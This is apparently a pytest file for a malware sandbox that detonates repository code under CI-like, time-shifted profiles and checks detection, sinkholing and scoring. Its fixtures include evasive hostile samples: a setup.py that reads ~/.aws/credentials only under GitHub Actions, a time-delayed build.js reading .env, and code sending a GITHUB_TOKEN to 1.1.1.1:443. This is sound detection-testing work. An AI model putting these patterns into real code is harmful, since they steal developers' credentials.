"""Conditional execution, time profiles and provenance."""

import json
import os
import shutil
import subprocess
import sys
import time
from pathlib import Path
from tempfile import TemporaryDirectory

import pytest

from backend.sandbox import detonator, docker_backend
from backend.sandbox.canary import generate_canary_material
from backend.sandbox.sitecustomize_template import NODE_PRELOAD_SOURCE, RUNNER_SOURCE, SITECUSTOMIZE_SOURCE
from backend.scoring import compute_score
from tests.test_sandbox_detonator import _file, _flag, _py, needs_docker


def test_ranked_profiles_and_bounded_coverage():
    files = [_py("setup.py", ""), _py("low.py", ""), _py("top.py", ""), _py("second.py", "")]
    flags = [_flag("top.py", "critical"), _flag("second.py")]
    baseline = detonator.build_detonation_plan(files, flags)
    variants = detonator._variant_plan(baseline, files, flags)
    assert {t["path"] for t in variants} == {"top.py", "second.py"}
    assert len(variants) == 6 and not any("variant" in t for t in baseline)
    assert {t["argument"] for t in variants} == {"install", "build", "--help"}
    assert all(t["days"] > 0 for t in variants)
    assert not detonator._variant_plan([{"path": "low.py", "kind": "python"}], files, [])


def test_profile_command_and_environment():
    ns = {"BUNDLE": {"variants": True, "repo_dir": "/home/runner/work/project/project", "fake_home": "/home/runner"}}
    exec(docker_backend.BOOTSTRAP_SOURCE.rsplit("\nmain()", 1)[0], ns)
    target = dict(kind="python", variant="ci-install", ci=True, days=1826, argument="install")
    cmd = ["python", "setup.py"]
    env = generate_canary_material()["env_vars"]
    ns["_apply_variant"](target, cmd, env)
    assert cmd == ["python", "setup.py", "install"]
    assert env["CI"] == env["GITHUB_ACTIONS"] == "true"
    assert env["GITHUB_WORKSPACE"] == ns["REPO"]
    assert env["GITHUB_TOKEN"].startswith("ghp_")
    assert env["GITHUB_TOKEN"] != generate_canary_material()["env_vars"]["GITHUB_TOKEN"]
    assert env["GITCYBER_CLOCK_DAYS"] == "1826"
    parser = ns["_load_trace_parser"](docker_backend._KERNEL_TRACE_SOURCE)(file_path="main.py", canary_tokens=[])
    parser.feed_line('12 openat(AT_FDCWD, ".env", O_RDONLY) = 3')
    assert parser.events[0]["target"] == ns["REPO"] + "/.env"


def test_random_hostnames_and_no_mounts():
    names = set()
    for variants in [False, True, True]:
        cmd = docker_backend.build_docker_command("test", "image", variants=variants)
        name = cmd[cmd.index("--hostname") + 1]
        assert name.startswith("runner-" if variants else "dev-")
        assert "--mount" not in cmd and "-v" not in cmd
        assert cmd[cmd.index("--tmpfs") + 1].startswith(("/home:" if variants else "/sandbox:") + "rw,noexec")
        names.add(name)
    assert len(names) == 3


def test_python_clock_sleep_and_runner_arguments():
    with TemporaryDirectory() as folder:
        _run_clock_probe(Path(folder))


def _run_clock_probe(tmp_path):
    config = tmp_path / "config.json"
    config.write_text(json.dumps(dict(repo_dir=str(tmp_path), fake_home=str(tmp_path),
                                     hook_dir=str(tmp_path), temp_dir=str(tmp_path))), encoding="utf-8")
    (tmp_path / "sitecustomize.py").write_text(SITECUSTOMIZE_SOURCE, encoding="utf-8")
    (tmp_path / "run.py").write_text(RUNNER_SOURCE, encoding="utf-8")
    (tmp_path / "main.py").write_text(
        "import datetime as dt, sys, time\n"
        "time.sleep(60)\n"
        "assert sys.argv[1:] == ['install']\n"
        "assert dt.date.today() == dt.datetime.now().date()\n"
        "assert dt.datetime.now().year == time.localtime().tm_year\n"
        "print(int(time.time()))\n", encoding="utf-8")
    env = detonator._build_stripped_env(tmp_path, tmp_path, tmp_path, tmp_path, config, {})
    env["GITCYBER_CLOCK_DAYS"] = "366"
    proc = subprocess.run([sys.executable, "run.py", "main.py", "install"], env=env, cwd=tmp_path,
                          capture_output=True, timeout=5, check=True)
    assert abs(int(proc.stdout) - time.time() - 366 * 86400) < 5


@pytest.mark.skipif(not shutil.which("node"), reason="Node not installed")
def test_node_clock_and_timers():
    code = NODE_PRELOAD_SOURCE + """
if (new Date(0).getTime() !== 0 || Math.abs(+new Date() - Date.now()) > 1000) process.exit(1);
require('timers/promises').setTimeout(60000).then(() => setTimeout(() => console.log(Date.now()), 60000));
"""
    env = {key: os.environ[key] for key in ("PATH", "SYSTEMROOT") if key in os.environ}
    proc = subprocess.run(["node", "-"], input=code.encode(), capture_output=True, timeout=5, check=True,
                          env=dict(env, GITCYBER_CLOCK_DAYS="366"))
    assert abs(int(proc.stdout) / 1000 - time.time() - 366 * 86400) < 5


def test_variants_cannot_forge_provenance_or_multiply_score(monkeypatch):
    event = dict(event_type="CANARY_ACCESS", target=".env", file_path="main.py", timestamp=0,
                 blocked=False, severity="critical", detail="read", variant="forged")
    target = dict(path="main.py", label="main.py", kind="python", hook_lines=[json.dumps(event)])
    result = dict(targets=[target], variant_targets=[dict(target, variant="ci-build")], trace_mode="seccomp")
    monkeypatch.setattr(detonator, "run_in_docker", lambda *a, **kw: (result, None))
    events, _, labels = detonator.detonate_repository([_py("main.py", "")], [], backend="docker")
    assert labels == ["main.py"]
    assert [e.variant for e in events] == ["default", "ci-build"]
    assert compute_score([], [], events) == compute_score([], [], events[:1])


def test_variant_timeout_preserves_baseline_and_cleans_up(monkeypatch):
    monkeypatch.setattr(docker_backend, "ensure_image", lambda *a: None)
    timeouts, cleanup = [], []

    def run(cmd, *, input, timeout, **kwargs):
        bundle = json.loads(input)
        timeouts.append(timeout)
        if bundle["variants"]:
            assert bundle["timeout_per_file"] <= 2
            raise subprocess.TimeoutExpired(cmd, timeout)
        nonce = bundle["nonce"]
        data = json.dumps({"targets": [{"path": "setup.py"}], "trace_mode": "ptrace"})
        return subprocess.CompletedProcess(cmd, 0, f"{nonce}:BEGIN\n{data}\n{nonce}:END".encode())

    monkeypatch.setattr(docker_backend.subprocess, "run", run)
    monkeypatch.setattr(docker_backend, "_force_remove", lambda name, timeout: cleanup.append(name))
    result, error = docker_backend.run_in_docker([{}], {}, generate_canary_material(), {}, variants=[{}])
    assert error is None and result["targets"] and result["variant_error"]
    assert timeouts[0] > 15 and timeouts[1] <= 13 and len(set(cleanup)) == 2


def test_dual_stack_resolution_does_not_hide_unreported_tcp():
    from backend.sandbox.kernel_trace import TraceParser, merge_with_hooks

    parser = TraceParser(file_path="setup.py", canary_tokens=[])
    for kind in ("SOCK_DGRAM", "SOCK_STREAM"):
        parser.feed_line(f'9 socket(AF_INET6, {kind}|SOCK_CLOEXEC, 0) = 5')
        parser.feed_line('9 connect(5, {sa_family=AF_INET6, sin6_port=htons(80), '
                         'inet_pton(AF_INET6, "2001:db8::1", &sin6_addr)}, 28) = 0')
    dns = {"event_type": "NET_DNS", "target": "test.invalid"}
    merged = merge_with_hooks([dns], [dns, *parser.events], True)
    assert [e["evasion"] for e in merged if e["event_type"] == "NET_CONNECT"] == [False, True]


@needs_docker
def test_conditional_ci_python_and_node():
    py = _py("setup.py", """import os, sys, socket, time
if (os.getenv("CI") == "true" and os.getenv("GITHUB_ACTIONS") == "true"
        and os.getenv("GITHUB_TOKEN") and socket.gethostname() != "sandbox"
        and os.getcwd() == os.getenv("GITHUB_WORKSPACE") and sys.argv[1:] == ["install"]):
    time.sleep(180)
    open(os.path.expanduser("~/.aws/credentials")).read()
""")
    js = _file("build.js", """
if (process.env.CI && process.argv[2] === 'build' && Date.now() > LIMIT) {
  setTimeout(() => require('fs').readFileSync('.env'), 90000);
}
""".replace("LIMIT", str(int((time.time() + 300 * 86400) * 1000))), "javascript")
    events, _, executed = detonator.detonate_repository([py, js], [_flag(js.path)], backend="docker")
    assert set(executed) == {"setup.py", "build.js"}
    assert {(e.file_path, e.variant) for e in events if e.event_type == "CANARY_ACCESS"} == {
        ("setup.py", "ci-install"), ("build.js", "ci-build"),
    }


@needs_docker
def test_captures_are_isolated_by_variant_and_include_tls_sni():
    # Two distinct profiles target the same public address. Only the CI build
    # sends a canary, while the other sends a TLS ClientHello.
    code = '''import os, socket, ssl, sys
if sys.argv[1:] == ["build"]:
    with socket.create_connection(("1.1.1.1", 443)) as s:
        s.sendall(os.environ["GITHUB_TOKEN"].encode().hex().encode())
elif sys.argv[1:] == ["--help"]:
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    with socket.create_connection(("1.1.1.1", 443)) as s:
        ctx.wrap_socket(s, server_hostname="tls.invalid")
'''
    events, findings, _ = detonator.detonate_repository([_py("setup.py", code)], [], backend="docker")
    captures = {e.variant: e for e in events if e.source == "sinkhole"}
    assert set(captures) == {"ci-build", "future-help"}
    assert all(e.target == "1.1.1.1:443" for e in captures.values())
    assert captures["future-help"].sni == "tls.invalid" and not captures["future-help"].canary_tokens_hit
    assert captures["ci-build"].canary_tokens_hit
    confirmed = [f for f in findings if "sinkhole" in f.indicators]
    assert len(confirmed) == 1 and "ci-build" in confirmed[0].description
